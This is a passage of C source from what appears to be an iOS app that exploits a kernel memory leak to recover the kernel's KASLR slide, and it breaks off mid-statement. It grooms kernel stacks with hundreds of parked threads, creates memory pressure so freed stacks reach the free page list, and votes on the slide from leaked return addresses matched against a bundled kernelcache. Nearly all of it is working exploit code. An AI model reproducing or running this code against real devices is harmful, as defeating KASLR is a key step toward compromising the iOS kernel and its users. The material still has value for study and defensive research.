/* Freed-page KASLR resolver by @ecc521 (https://x.com/ecc521).
 *
 * kaslr_slide: recover the kernel's KASLR slide from the pages the trigger
 * in leak.c returns, as the user running it. iOS only; the app builds this
 * file with -Dmain=kslide_main.
 *
 * Every address that follows a call instruction in __TEXT_EXEC of the
 * kernelcache the app bundles (KSLIDE_KC) is a static candidate return
 * address. Kernel stacks are the only kernel memory that reaches the free page
 * list unzeroed with return addresses in it (zone elements are zeroed on
 * free): threads park in a pipe read so each holds its stack, are released
 * together, and stack_collect() hands the freed stacks to the free page list
 * at its next 5 s tick, while memory is held so the pageout scan that runs it
 * keeps running. Each leaked 16 KiB page is searched for an AArch64
 * frame-record chain, and each saved return address in one votes for
 * (address - candidate). The slide they agree on is the answer.
 *
 * Exit 0 with the slide, 1 if none was found within the time budget.
 */
#define _DARWIN_C_SOURCE
#include <compression.h>
#include <errno.h>
#include <fcntl.h>
#include <mach-o/loader.h>
#include <mach/mach.h>
#include <mach/mach_host.h>
#include <os/proc.h>
#include <pthread.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/param.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <sys/time.h>
#include <unistd.h>

#include "kaslr_log.h"
#include "kaslr_slide.h"
#include "leak.h"

static KSLideLogCallback g_log_callback;
static void *g_log_context;
static KSLideResult g_result;
static char g_reason[160] = "not run";
static int g_trigger_unavailable;

int kslide_logf(int isError, const char *format, ...)
{
	char line[1024];
	va_list ap;
	va_start(ap, format);
	int length = vsnprintf(line, sizeof line, format, ap);
	va_end(ap);
	FILE *stream = isError ? stderr : stdout;
	(void)fputs(line, stream);
	(void)fflush(stream);
	if (g_log_callback)
		g_log_callback(g_log_context, line);
	return length;
}

void kslide_log_perror(const char *label)
{
	kslide_logf(1, "%s: %s\n", label, strerror(errno));
}

#define printf(...) kslide_logf(0, __VA_ARGS__)
#define fprintf(stream, ...) kslide_logf((stream) == stderr, __VA_ARGS__)
#define perror(label) kslide_log_perror(label)

#define KPAGE       16384u        /* hw.pagesize and kern.stack_size both */
#define KVA_MASK    0xFFFFFF0000000000ull
/* Kernel stacks sit in the same top-24-bit band as the kernelcache (0xffffff
 * on iOS). Set from com.apple.kernel's address. */
static uint64_t KVA_BAND = 0xFFFFFF0000000000ull;
#define MIN_VOTES   12            /* the vote refuses below this, or under 2x the runner-up */

static volatile int g_stop;

static double now(void)
{
	struct timeval tv;
	gettimeofday(&tv, NULL);
	return (double)tv.tv_sec + (double)tv.tv_usec / 1e6;
}

static unsigned sysctl_u32(const char *n)
{
	unsigned v = 0;
	size_t l = sizeof v;
	return sysctlbyname(n, &v, &l, NULL, 0) ? 0 : v;
}

/* --------------------------------------------------- the candidate set */

static const unsigned char *kc;
static size_t kc_len, kc_map_len;
static unsigned char *kc_map;
static uint64_t te_vmaddr, te_size, te_fileoff, kern_base;
static char kc_path[PATH_MAX], kc_uuid[40];

/* Set when no kernelcache for the running build could be loaded. The app then
 * reads freed pages without the slide instead of stopping. */
int kslide_kc_unusable;

static void kc_release(void)
{
	if (kc_map)
		munmap(kc_map, kc_map_len);
	kc = kc_map = NULL;
	kc_len = kc_map_len = 0;
	te_vmaddr = te_size = te_fileoff = kern_base = 0;
	kc_uuid[0] = 0;
}

/* The UUID taken is com.apple.kernel's own LC_UUID, which is what kern.uuid
 * reports; the collection's top-level LC_UUID never matches it. */
static int kc_try(const char *path)
{
	struct stat st;
	int fd = open(path, O_RDONLY);
	kc_release();
	if (fd < 0)
		return -1;
	if (fstat(fd, &st) || st.st_size < (off_t)sizeof(struct mach_header_64)) {
		close(fd);
		return -1;
	}
	unsigned char *raw = mmap(NULL, (size_t)st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
	close(fd);
	if (raw == MAP_FAILED)
		return -1;

	/* IMG4 wrapper around an LZFSE payload; world readable. */
	size_t off = 0;
	uint32_t magic = 0;
	if ((size_t)st.st_size >= 4)
		memcpy(&magic, raw, 4);
	for (size_t i = 0; magic != MH_MAGIC_64 && i + 4 < (size_t)st.st_size && i < 4096; i++)
		if (!memcmp(raw + i, "bvx", 3)) {
			off = i;
			break;
		}
	if (off) {
		size_t cap = 512u << 20;
		unsigned char *dst = mmap(NULL, cap, PROT_READ | PROT_WRITE,
					  MAP_PRIVATE | MAP_ANON, -1, 0);
		if (dst == MAP_FAILED) {
			munmap(raw, (size_t)st.st_size);
			return -1;
		}
		size_t n = compression_decode_buffer(dst, cap, raw + off,
						     (size_t)st.st_size - off, NULL,
						     COMPRESSION_LZFSE);
		munmap(raw, (size_t)st.st_size);
		if (!n) {
			munmap(dst, cap);
			return -1;
		}
		kc = kc_map = dst;
		kc_len = n;
		kc_map_len = cap;
	} else {
		kc = kc_map = raw;
		kc_len = kc_map_len = (size_t)st.st_size;
	}

	if (kc_len < sizeof(struct mach_header_64)) {
		kc_release();
		return -1;
	}
	const struct mach_header_64 *mh = (const void *)kc;
	if (mh->magic != MH_MAGIC_64 ||
	    mh->sizeofcmds > kc_len - sizeof *mh) {
		kc_release();
		return -1;
	}
	const unsigned char *p = kc + sizeof *mh;
	const unsigned char *commands_end = p + mh->sizeofcmds;
	for (uint32_t i = 0; i < mh->ncmds; i++) {
		if ((size_t)(commands_end - p) < sizeof(struct load_command)) {
			kc_release();
			return -1;
		}
		const struct load_command *lc = (const void *)p;
		if (lc->cmdsize < sizeof *lc ||
		    lc->cmdsize > (size_t)(commands_end - p)) {
			kc_release();
			return -1;
		}
		if (lc->cmd == LC_SEGMENT_64 &&
		    lc->cmdsize >= sizeof(struct segment_command_64)) {
			const struct segment_command_64 *sg = (const void *)p;
			if (!strcmp(sg->segname, "__TEXT_EXEC")) {
				te_vmaddr = sg->vmaddr;
				te_size = sg->vmsize;
				te_fileoff = sg->fileoff;
			}
		}
		/* LC_FILESET_ENTRY. The whole cache loads with one slide, so
		 * com.apple.kernel's header address plus the slide is the load
		 * address a debugger attached from outside prints. */
		if (lc->cmd == 0x80000035u && lc->cmdsize >= 32) {
			uint32_t eidoff;
			memcpy(&eidoff, p + 24, 4);
			if (eidoff < lc->cmdsize &&
			    memchr(p + eidoff, '\0', lc->cmdsize - eidoff) &&
			    !strcmp((const char *)p + eidoff, "com.apple.kernel")) {
				uint64_t fo;
				memcpy(&kern_base, p + 8, 8);
				memcpy(&fo, p + 16, 8);
				if (fo <= kc_len - sizeof(struct mach_header_64)) {
					const struct mach_header_64 *em = (const void *)(kc + fo);
					if (em->magic != MH_MAGIC_64 ||
					    em->sizeofcmds > kc_len - (size_t)fo - sizeof *em) {
						kc_release();
						return -1;
					}
					const unsigned char *q = (const unsigned char *)em + sizeof *em;
					const unsigned char *embedded_end = q + em->sizeofcmds;
					for (uint32_t j = 0; j < em->ncmds; j++) {
						if ((size_t)(embedded_end - q) < sizeof(struct load_command)) {
							kc_release();
							return -1;
						}
						const struct load_command *el = (const void *)q;
						if (el->cmdsize < sizeof *el ||
						    el->cmdsize > (size_t)(embedded_end - q)) {
							kc_release();
							return -1;
						}
						if (el->cmd == LC_UUID && el->cmdsize >= 24) {
							const unsigned char *u = q + 8;
							snprintf(kc_uuid, sizeof kc_uuid,
								 "%02X%02X%02X%02X-%02X%02X-%02X%02X-"
								 "%02X%02X-%02X%02X%02X%02X%02X%02X",
								 u[0], u[1], u[2], u[3], u[4], u[5], u[6], u[7],
								 u[8], u[9], u[10], u[11], u[12], u[13], u[14], u[15]);
							break;
						}
						q += el->cmdsize;
					}
				}
			}
		}
		p += lc->cmdsize;
	}
	if (!te_vmaddr || !kern_base) {
		kc_release();
		return -1;
	}
	snprintf(kc_path, sizeof kc_path, "%s", path);
	return 0;
}

/* kern.uuid is unreadable from an iOS app, which used to skip the build check
 * and run against the wrong kernelcache. Then the kernel's own version string
 * (kern.version) must appear in the cache. Returns 1 if the cache is the
 * running kernel's. */
static int kc_is_running(const char *want_uuid)
{
	if (want_uuid[0])
		return !strcasecmp(kc_uuid, want_uuid);
	char ver[256];
	size_t vl = sizeof ver;
	if (sysctlbyname("kern.version", ver, &vl, NULL, 0) || vl < 16)
		return 0;
	return memmem(kc, kc_len, ver, strnlen(ver, sizeof ver)) != NULL;
}

/* An app cannot read the device's own kernelcache, so the app bundles the
 * public one for the build and names it in KSLIDE_KC. A candidate set built
 * from a kernel that is not running never agrees on anything, so the cache has
 * to be the running build's. */
static int kc_load(void)
{
	char want[64] = "";
	size_t wl = sizeof want;

	if (sysctlbyname("kern.uuid", want, &wl, NULL, 0))
		want[0] = 0;
	const char *named = getenv("KSLIDE_KC");
	if (!named) {
		fprintf(stderr, "KSLIDE_KC is not set: no kernelcache to build the "
			"candidate set from\n");
		return -1;
	}
	if (kc_try(named)) {
		fprintf(stderr, "cannot parse the kernelcache at %s\n", named);
		return -1;
	}
	if (!kc_is_running(want)) {
		fprintf(stderr, "%s carries com.apple.kernel %s, which is not the "
			"running kernel (kern.uuid %s): wrong build\n", named, kc_uuid,
			want[0] ? want : "unreadable, kern.version not found in it");
		kc_release();
		return -1;
	}
	return 0;
}

static int is_call(uint32_t insn)
{
	return (insn & 0xFC000000u) == 0x94000000u ||   /* BL imm26 */
	       (insn & 0xFFFFFC1Fu) == 0xD63F0000u ||   /* BLR Xn   */
	       (insn & 0xFFFFFC1Fu) == 0xD63F081Fu ||   /* BLRAAZ   */
	       (insn & 0xFFFFFC1Fu) == 0xD63F0C1Fu ||   /* BLRABZ   */
	       (insn & 0xFFFFFC00u) == 0xD73F0800u ||   /* BLRAA    */
	       (insn & 0xFFFFFC00u) == 0xD73F0C00u;     /* BLRAB    */
}

/* __TEXT_EXEC is far under 4 GiB, so a candidate is identified by its low 32
 * bits, and slides are 16 KiB aligned. Bucket candidates by their low 14 bits
 * so matching one disclosed word costs one bucket walk. */
#define SLIDE_ALIGN 0x4000u
#define NSLIDES     (1u << 18)
static uint32_t *ra_flat, *ra_off;
static size_t ra_n;

static int ra_build(void)
{
	if (te_fileoff >= kc_len)
		return -1;
	uint64_t available = kc_len - (size_t)te_fileoff;
	uint64_t scan_size = te_size < available ? te_size : available;
	if (scan_size < 4 || scan_size / 4 > SIZE_MAX / sizeof(uint32_t))
		return -1;
	size_t n = (size_t)(scan_size / 4);
	uint32_t *tmp = malloc(n * sizeof *tmp);
	uint32_t *cnt = calloc(SLIDE_ALIGN + 1, sizeof *cnt);
	uint32_t *cur = malloc((SLIDE_ALIGN + 1) * sizeof *cur);
	ra_off = malloc((SLIDE_ALIGN + 1) * sizeof *ra_off);
	if (!tmp || !cnt || !cur || !ra_off) {
		free(tmp);
		free(cnt);
		free(cur);
		free(ra_off);
		ra_off = NULL;
		return -1;
	}

	const unsigned char *base = kc + te_fileoff;
	size_t k = 0;
	for (size_t i = 0; i < n; i++) {
		uint32_t insn;
		memcpy(&insn, base + i * 4, 4);
		if (is_call(insn))
			tmp[k++] = (uint32_t)(te_vmaddr + i * 4 + 4);
	}
	for (size_t i = 0; i < k; i++)
		cnt[tmp[i] & (SLIDE_ALIGN - 1)]++;
	uint32_t acc = 0;
	for (uint32_t b = 0; b < SLIDE_ALIGN; b++) {
		ra_off[b] = acc;
		acc += cnt[b];
	}
	ra_off[SLIDE_ALIGN] = acc;
	ra_flat = malloc((size_t)(acc ? acc : 1) * sizeof *ra_flat);
	if (!ra_flat) {
		free(tmp);
		free(cnt);
		free(cur);
		free(ra_off);
		ra_off = NULL;
		return -1;
	}
	memcpy(cur, ra_off, (SLIDE_ALIGN + 1) * sizeof *cur);
	for (size_t i = 0; i < k; i++)
		ra_flat[cur[tmp[i] & (SLIDE_ALIGN - 1)]++] = tmp[i];
	free(tmp);
	free(cnt);
	free(cur);
	ra_n = k;
	return k == 0 ? -1 : 0;
}

/* --------------------------------------------------------------- groom */

/* Threads asleep in a pipe read hold their kernel stacks (msleep keeps the
 * stack). Closing the write end wakes them all, so PARK stacks go back to the
 * stack free list at once, and stack_collect() hands what exceeds its target
 * to the VM free page list at the next 5 s stack tick.
 *
 * The pool waits on a Mach semaphore between parks, which blocks with a
 * continuation and holds no stack. A park therefore holds PARK stacks only
 * from the first semaphore_signal() to the close, ~13 ms for PARK on 4 cores.
 * A tick inside that window adds PARK to the collection target, which then
 * takes ~20 s to decay, so the window is kept as short as it can be. */
#define PARK 800
#define PARK_POOL 1900   /* kern.num_taskthreads is 2048 */
static semaphore_t park_gate;
static volatile int park_rfd = -1, parked, unparked, park_made;
static volatile int park_stop;
static pthread_t park_threads[PARK_POOL];

static void *park_thread(void *v)
{
	(void)v;
	char c;
	for (;;) {
		if (semaphore_wait(park_gate) != KERN_SUCCESS)
			return NULL;
		if (park_stop)
			return NULL;
		__sync_fetch_and_add(&parked, 1);
		(void)!read(park_rfd, &c, 1);
		__sync_fetch_and_add(&unparked, 1);
	}
}

/* Grow the pool to n threads. It starts at PARK and grows only when a park
 * is not enough, because at exit every pool thread needs a stack again to
 * terminate, and that is a window like a park's. */
static int park_grow(int n)
{
	pthread_attr_t attr;
	if (!park_gate &&
	    semaphore_create(mach_task_self(), &park_gate, SYNC_POLICY_FIFO, 0))
		return -1;
	if (n > PARK_POOL)
		n = PARK_POOL;
	if (park_made >= n)
		return 0;
	park_stop = 0;
	pthread_attr_init(&attr);
	pthread_attr_setstacksize(&attr, 16 * 1024);
	while (park_made < n &&
	       !pthread_create(&park_threads[park_made], &attr, park_thread, NULL))
		park_made++;
	pthread_attr_destroy(&attr);
	usleep(20 * 1000);       /* let the new threads reach the gate */
	return park_made ? 0 : -1;
}

static void park_release(void)
{
	if (!park_gate)
		return;
	park_stop = 1;
	for (int i = 0; i < park_made; i++)
		semaphore_signal(park_gate);
	for (int i = 0; i < park_made; i++)
		pthread_join(park_threads[i], NULL);
	semaphore_destroy(mach_task_self(), park_gate);
	park_gate = MACH_PORT_NULL;
	park_made = 0;
	parked = unparked = 0;
	park_rfd = -1;
	park_stop = 0;
}

/* Park n stacks. Returns how long they were held, in seconds. */
static double kstack_park(int n)
{
	int fd[2];
	if (n > park_made)
		n = park_made;
	if (n <= 0 || pipe(fd))
		return 0;
	park_rfd = fd[0];
	parked = unparked = 0;
	double t = now();
	for (int i = 0; i < n; i++)
		semaphore_signal(park_gate);
	for (int i = 0; i < 2000 && parked < n; i++)
		usleep(100);
	usleep(2000);            /* the last ones from the counter into msleep */
	close(fd[1]);
	for (int i = 0; i < 2000 && unparked < parked; i++)
		usleep(100);
	double held = now() - t;
	close(fd[0]);
	return held;
}

/* stack_collect() runs from the pageout garbage collector, which runs only
 * while the pageout scan is active, which is only while free pages are under
 * vm.vm_page_free_target. Incompressible anonymous memory is held to keep them
 * there. Filling to the app's jetsam headroom is unsafe on large-RAM devices:
 * pageout compresses the held pages into the compressor, and the old CPR limit
 * let the compressor approach its own limit on 12 GB iPads, causing a
 * vm-compressor-space-shortage jetsam. Instead:
 *  - hold at most 45% of physical RAM and keep SQ_APP_MARGIN of app headroom,
 *  - stop growth at conservative compressor limits computed from the baseline
 *    sample and capped well below the observed 12 GB failure,
 *  - grow only while free pages are above SQ_FREE_GOAL_PAGES, in chunks
 *    budgeted from the latest fresh host_statistics64 sample so free pages
 *    cannot fall from the goal to the reserve within one sample window,
 *  - keep held pages referenced from sustain_thread so pageout reactivates
 *    them instead of compressing them, and
 *  - rotate the oldest chunk once the hard hold cap is reached so allocation
 *    pressure continues without growing the hold past the cap.
 *
 * host_statistics64 is rate-limited per caller to a randomized 2-10 fresh
 * queries per one-second window (cached results afterwards). Polling no more
 * often than every 550 ms keeps at most two calls in a window, so samples stay
 * fresh. The chunk budget still halves the free headroom above the floor on
 * every sample to tolerate a cached sample and concurrent allocation. */
#define SQ_CHUNK (4u << 20)
#define SQ_CHUNK_PAGES (SQ_CHUNK / KPAGE)
#define SQ_APP_MARGIN (512ull << 20)
#define SQ_MAX_HOLD_PCT 45u
#define SQ_FREE_GOAL_PAGES 1024u
#define SQ_FREE_FLOOR_PAGES 512u
#define SQ_COMP_ABS_GROW_PCT 25u
#define SQ_COMP_ABS_SHRINK_PCT 30u
#define SQ_COMP_ABS_EMERGENCY_PCT 35u
#define SQ_COMP_DELTA_GROW_PCT 10u
#define SQ_COMP_DELTA_SHRINK_PCT 14u
#define SQ_COMP_DELTA_EMERGENCY_PCT 18u
#define SQ_UNCOMP_ABS_GROW_PCT 30u
#define SQ_UNCOMP_ABS_SHRINK_PCT 35u
#define SQ_UNCOMP_ABS_EMERGENCY_PCT 40u
#define SQ_UNCOMP_DELTA_GROW_PCT 14u
#define SQ_UNCOMP_DELTA_SHRINK_PCT 18u
#define SQ_UNCOMP_DELTA_EMERGENCY_PCT 22u
#define SQ_SAMPLE_INTERVAL 0.55
#define SQ_MAX_BURST_CHUNKS 128
#define SQ_ROTATE_EXTRA 8
#define SQ_DROP_SHRINK 16
#define SQ_DROP_EMERGENCY 64
#define SQ_FILL_INTERVAL_US (2 * 1000)
#define SQ_LOG_CHUNKS 128

typedef struct {
	uint64_t free_pages;
	uint64_t external_pages;
	uint64_t compressor_pages;
	uint64_t uncompressed_pages;
	uint64_t compressions;
	uint64_t decompressions;
	uint64_t reactivations;
	uint64_t pageouts;
	uint64_t purges;
} SqVMStats;

static void **sq;
static volatile int sq_n;
static int sq_cap;
static int sq_alloc_cap;
static volatile int sustain_stop;
static volatile int sq_sustain_on;
static pthread_t sustain_tid;
static int sustain_live;

static pthread_mutex_t sq_lock = PTHREAD_MUTEX_INITIALIZER;
static mach_port_t sq_host;
static uint64_t sq_mem_pages;
static uint64_t sq_avail_floor_pages;
static uint64_t sq_base_comp_pages;
static uint64_t sq_base_uncomp_pages;
static uint64_t sq_comp_grow_pages;
static uint64_t sq_comp_shrink_pages;
static uint64_t sq_comp_emergency_pages;
static uint64_t sq_uncomp_grow_pages;
static uint64_t sq_uncomp_shrink_pages;
static uint64_t sq_uncomp_emergency_pages;
static SqVMStats sq_vm;
static int sq_vm_valid;
static int sq_vm_warned;
static unsigned sq_sample_gen;
static unsigned sq_budget_gen;
static int sq_grow_budget;
static unsigned sq_drop_gen;
static double sq_last_sample;
static double sq_last_note_time;
static int sq_last_note_code = -1;

static unsigned long long sq_pages_mb(uint64_t pages)
{
	return (unsigned long long)((pages * KPAGE) >> 20);
}

static void sq_fill(uint64_t *p, uint64_t x)
{
	size_t seed = (1u << 20) / 8;
	for (size_t i = 0; i < seed; i++) {
		x ^= x << 13;
		x ^= x >> 7;
		x ^= x << 17;
		p[i] = x;
	}
	for (size_t o = seed; o < SQ_CHUNK / 8; o += seed)
		memcpy(p + o, p, 1u << 20);
}

static int sq_vm_sample(double t)
{
	if ((sq_vm_valid || sq_last_sample > 0) &&
	    t - sq_last_sample < SQ_SAMPLE_INTERVAL)
		return sq_vm_valid;
	if (!sq_host)
		sq_host = mach_host_self();
	vm_statistics64_data_t vs;
	mach_msg_type_number_t count = HOST_VM_INFO64_COUNT;
	memset(&vs, 0, sizeof vs);
	kern_return_t kr = host_statistics64(sq_host, HOST_VM_INFO64,
	                                     (host_info64_t)&vs, &count);
	sq_last_sample = t;
	if (kr != KERN_SUCCESS || count != HOST_VM_INFO64_COUNT) {
		if (!sq_vm_warned) {
			sq_vm_warned = 1;
			printf("[*] squeeze: host_statistics64 failed kr=0x%x count=%u; "
			       "refusing to hold without pressure feedback\n",
			       kr, (unsigned)count);
		}
		sq_vm_valid = 0;
		return 0;
	}
	SqVMStats next;
	next.free_pages = vs.free_count > vs.speculative_count ?
		(uint64_t)(vs.free_count - vs.speculative_count) : 0;
	next.external_pages = vs.external_page_count;
	next.compressor_pages = vs.compressor_page_count;
	next.uncompressed_pages = vs.total_uncompressed_pages_in_compressor;
	next.compressions = vs.compressions;
	next.decompressions = vs.decompressions;
	next.reactivations = vs.reactivations;
	next.pageouts = vs.pageouts;
	next.purges = vs.purges;
	sq_vm = next;
	sq_vm_valid = 1;
	sq_sample_gen++;
	return 1;
}

static uint64_t sq_available_pages(const SqVMStats *v)
{
	return v->free_pages + v->external_pages;
}

static int sq_comp_elevated(const SqVMStats *v, uint64_t comp_limit,
                            uint64_t uncomp_limit)
{
	if (comp_limit && v->compressor_pages > comp_limit)
		return 1;
	if (uncomp_limit && v->uncompressed_pages > uncomp_limit)
		return 1;
	return 0;
}

static int sq_comp_grow_elevated(const SqVMStats *v)
{
	return sq_comp_elevated(v, sq_comp_grow_pages, sq_uncomp_grow_pages);
}

static int sq_comp_shrink_elevated(const SqVMStats *v)
{
	return sq_comp_elevated(v, sq_comp_shrink_pages, sq_uncomp_shrink_pages);
}

static int sq_comp_emergency_elevated(const SqVMStats *v)
{
	return sq_comp_elevated(v, sq_comp_emergency_pages,
	                        sq_uncomp_emergency_pages);
}

static int sq_available_low(const SqVMStats *v)
{
	return sq_avail_floor_pages &&
	       sq_available_pages(v) < sq_avail_floor_pages;
}

static const char *sq_backoff_reason(const SqVMStats *v, uint64_t proc_avail,
                                     int emergency)
{
	if (emergency) {
		if (sq_comp_emergency_elevated(v))
			return "compressor";
		if (sq_avail_floor_pages &&
		    sq_available_pages(v) < sq_avail_floor_pages * 3 / 4)
			return "available";
		if (proc_avail < SQ_APP_MARGIN / 2)
			return "process";
		return NULL;
	}
	if (sq_comp_shrink_elevated(v))
		return "compressor";
	if (sq_available_low(v))
		return "available";
	if (proc_avail < SQ_APP_MARGIN)
		return "process";
	return NULL;
}

static int sq_grow_budget_for(const SqVMStats *v)
{
	if (sq_budget_gen == sq_sample_gen)
		return sq_grow_budget;
	sq_budget_gen = sq_sample_gen;
	if (!v || v->free_pages <= SQ_FREE_GOAL_PAGES) {
		sq_grow_budget = 0;
		return 0;
	}
	if (v->free_pages <= SQ_FREE_FLOOR_PAGES) {
		sq_grow_budget = 0;
		return 0;
	}
	uint64_t headroom = v->free_pages - SQ_FREE_FLOOR_PAGES;
	uint64_t chunks = (headroom / 2) / SQ_CHUNK_PAGES;
	if (chunks < 1)
		chunks = 1;
	if (chunks > SQ_MAX_BURST_CHUNKS)
		chunks = SQ_MAX_BURST_CHUNKS;
	sq_grow_budget = (int)chunks;
	return sq_grow_budget;
}

static const char *sq_grow_blocker(const SqVMStats *v, uint64_t proc_avail)
{
	if (!v)
		return "vm-stats";
	if (proc_avail <= SQ_APP_MARGIN + SQ_CHUNK)
		return "process-headroom";
	if (sq_comp_shrink_elevated(v))
		return "compressor";
	if (sq_comp_grow_elevated(v))
		return "compressor-grow-limit";
	if (sq_available_low(v))
		return "available-floor";
	if (v->free_pages <= SQ_FREE_GOAL_PAGES)
		return "free-goal";
	if (sq_n >= sq_cap + SQ_ROTATE_EXTRA)
		return "hold-cap";
	if (sq_grow_budget_for(v) <= 0)
		return "sample-budget";
	return NULL;
}

static void sq_log_state(const char *verb, const char *reason, double t,
                         uint64_t proc_avail)
{
	(void)t;
	size_t held = (size_t)sq_n * (SQ_CHUNK >> 20);
	if (sq_vm_valid) {
		if (reason && *reason) {
			printf("    squeeze %s: held %zu MB (%d/%d chunks), proc %zu MB, "
			       "free %llu MB, file %llu MB, avail %llu MB, "
			       "comp %llu MB, uncomp %llu MB: %s\n",
			       verb, held, sq_n, sq_cap, (size_t)(proc_avail >> 20),
			       sq_pages_mb(sq_vm.free_pages),
			       sq_pages_mb(sq_vm.external_pages),
			       sq_pages_mb(sq_available_pages(&sq_vm)),
			       sq_pages_mb(sq_vm.compressor_pages),
			       sq_pages_mb(sq_vm.uncompressed_pages), reason);
		} else {
			printf("    squeeze %s: held %zu MB (%d/%d chunks), proc %zu MB, "
			       "free %llu MB, file %llu MB, avail %llu MB, "
			       "comp %llu MB, uncomp %llu MB\n",
			       verb, held, sq_n, sq_cap, (size_t)(proc_avail >> 20),
			       sq_pages_mb(sq_vm.free_pages),
			       sq_pages_mb(sq_vm.external_pages),
			       sq_pages_mb(sq_available_pages(&sq_vm)),
			       sq_pages_mb(sq_vm.compressor_pages),
			       sq_pages_mb(sq_vm.uncompressed_pages));
		}
	} else {
		printf("    squeeze %s: held %zu MB (%d/%d chunks), proc %zu MB%s%s\n",
		       verb, held, sq_n, sq_cap, (size_t)(proc_avail >> 20),
		       reason && *reason ? ": " : "", reason && *reason ? reason : "");
	}
}

static void sq_note(int code, const char *reason, double t,
                    uint64_t proc_avail, int force)
{
	static const char *const verbs[] = {
		"state", "grow", "backoff", "emergency"
	};
	if (code < 0 || code > 3)
		code = 0;
	if (!force && code == sq_last_note_code &&
	    t - sq_last_note_time < 1.0)
		return;
	sq_last_note_code = code;
	sq_last_note_time = t;
	sq_log_state(verbs[code], reason, t, proc_avail);
}

static int sq_append_chunk(void)
{
	pthread_mutex_lock(&sq_lock);
	int room = sq_n < sq_alloc_cap;
	pthread_mutex_unlock(&sq_lock);
	if (!room)
		return 0;
	uint64_t *p = mmap(NULL, SQ_CHUNK, PROT_READ | PROT_WRITE,
	                   MAP_PRIVATE | MAP_ANON, -1, 0);
	if (p == MAP_FAILED)
		return 0;
	sq_fill(p, 0x9E3779B97F4A7C15ull ^ (uint64_t)sq_n << 32);
	pthread_mutex_lock(&sq_lock);
	if (sq_n >= sq_alloc_cap) {
		pthread_mutex_unlock(&sq_lock);
		munmap(p, SQ_CHUNK);
		return 0;
	}
	sq[sq_n++] = p;
	pthread_mutex_unlock(&sq_lock);
	return 1;
}

static int sq_drop_oldest(int max_drop)
{
	int dropped = 0;
	while (dropped < max_drop) {
		void *p = NULL;
		pthread_mutex_lock(&sq_lock);
		if (sq_n <= 0) {
			pthread_mutex_unlock(&sq_lock);
			break;
		}
		p = sq[0];
		if (sq_n > 1)
			memmove(&sq[0], &sq[1],
			        (size_t)(sq_n - 1) * sizeof sq[0]);
		sq[--sq_n] = NULL;
		pthread_mutex_unlock(&sq_lock);
		if (p)
			munmap(p, SQ_CHUNK);
		dropped++;
	}
	return dropped;
}

/* Walking held memory that pageout has compressed pulls it back in, which
 * keeps free pages low without growing the footprint. Touch one page at a
 * time under sq_lock so an emergency drop never waits on a whole chunk walk,
 * and stop immediately when compressor pressure disables sustaining. */
static void *sustain_thread(void *v)
{
	(void)v;
	while (!sustain_stop) {
		if (!sq_sustain_on) {
			usleep(20 * 1000);
			continue;
		}
		uint64_t acc = 0;
		for (int i = 0; i < sq_n && !sustain_stop && sq_sustain_on; i++) {
			for (size_t j = 0; j < SQ_CHUNK / 8; j += KPAGE / 8) {
				int keep;
				pthread_mutex_lock(&sq_lock);
				if (i < sq_n && sq[i])
					acc += ((volatile uint64_t *)sq[i])[j];
				keep = !sustain_stop && sq_sustain_on;
				pthread_mutex_unlock(&sq_lock);
				if (!keep)
					break;
			}
		}
		(void)acc;
		usleep(50 * 1000);
	}
	return NULL;
}

static uint64_t sq_limit(uint64_t base, uint64_t abs_pct, uint64_t delta_pct)
{
	uint64_t absolute = sq_mem_pages * abs_pct / 100;
	uint64_t relative = base + sq_mem_pages * delta_pct / 100;
	return absolute < relative ? absolute : relative;
}

static void sq_configure(void)
{
	uint64_t memsize = 0;
	size_t ml = sizeof memsize;
	if (sysctlbyname("hw.memsize", &memsize, &ml, NULL, 0) != 0)
		memsize = 0;
	sq_mem_pages = memsize ? memsize / KPAGE : 0;
	if (!sq_vm_valid && !sq_vm_warned)
		sq_vm_sample(now());
	uint64_t proc_avail = os_proc_available_memory();
	if (sq_mem_pages) {
		uint64_t critical_pct = memsize <= (3ull << 30) ? 5 : 4;
		sq_avail_floor_pages = sq_mem_pages * critical_pct * 2 / 100;
		sq_base_comp_pages = sq_vm_valid ? sq_vm.compressor_pages : 0;
		sq_base_uncomp_pages = sq_vm_valid ? sq_vm.uncompressed_pages : 0;
		sq_comp_grow_pages = sq_limit(sq_base_comp_pages,
			SQ_COMP_ABS_GROW_PCT, SQ_COMP_DELTA_GROW_PCT);
		sq_comp_shrink_pages = sq_limit(sq_base_comp_pages,
			SQ_COMP_ABS_SHRINK_PCT, SQ_COMP_DELTA_SHRINK_PCT);
		sq_comp_emergency_pages = sq_limit(sq_base_comp_pages,
			SQ_COMP_ABS_EMERGENCY_PCT, SQ_COMP_DELTA_EMERGENCY_PCT);
		sq_uncomp_grow_pages = sq_limit(sq_base_uncomp_pages,
			SQ_UNCOMP_ABS_GROW_PCT, SQ_UNCOMP_DELTA_GROW_PCT);
		sq_uncomp_shrink_pages = sq_limit(sq_base_uncomp_pages,
			SQ_UNCOMP_ABS_SHRINK_PCT, SQ_UNCOMP_DELTA_SHRINK_PCT);
		sq_uncomp_emergency_pages = sq_limit(sq_base_uncomp_pages,
			SQ_UNCOMP_ABS_EMERGENCY_PCT,
			SQ_UNCOMP_DELTA_EMERGENCY_PCT);
	} else {
		sq_avail_floor_pages = 0;
		sq_base_comp_pages = 0;
		sq_base_uncomp_pages = 0;
		sq_comp_grow_pages = 0;
		sq_comp_shrink_pages = 0;
		sq_comp_emergency_pages = 0;
		sq_uncomp_grow_pages = 0;
		sq_uncomp_shrink_pages = 0;
		sq_uncomp_emergency_pages = 0;
	}
	uint64_t max_hold = sq_vm_valid && memsize ?
		memsize * SQ_MAX_HOLD_PCT / 100 : 0;
	if (proc_avail > SQ_APP_MARGIN) {
		uint64_t by_avail = proc_avail - SQ_APP_MARGIN;
		if (by_avail < max_hold)
			max_hold = by_avail;
	} else {
		max_hold = 0;
	}
	max_hold = max_hold / SQ_CHUNK * SQ_CHUNK;
	sq_cap = (int)(max_hold / SQ_CHUNK);
	sq_alloc_cap = sq_cap > 0 ? sq_cap + SQ_ROTATE_EXTRA : 0;
	if (sq_cap > 0) {
		sq = calloc((size_t)sq_alloc_cap, sizeof *sq);
		if (!sq) {
			sq_cap = 0;
			sq_alloc_cap = 0;
		}
	}
	printf("[*] squeeze plan: RAM %llu MB, avail %zu MB, hold cap %d MB (<=%u%%), "
	       "free goal/floor %u/%u pages, avail floor %llu MB, "
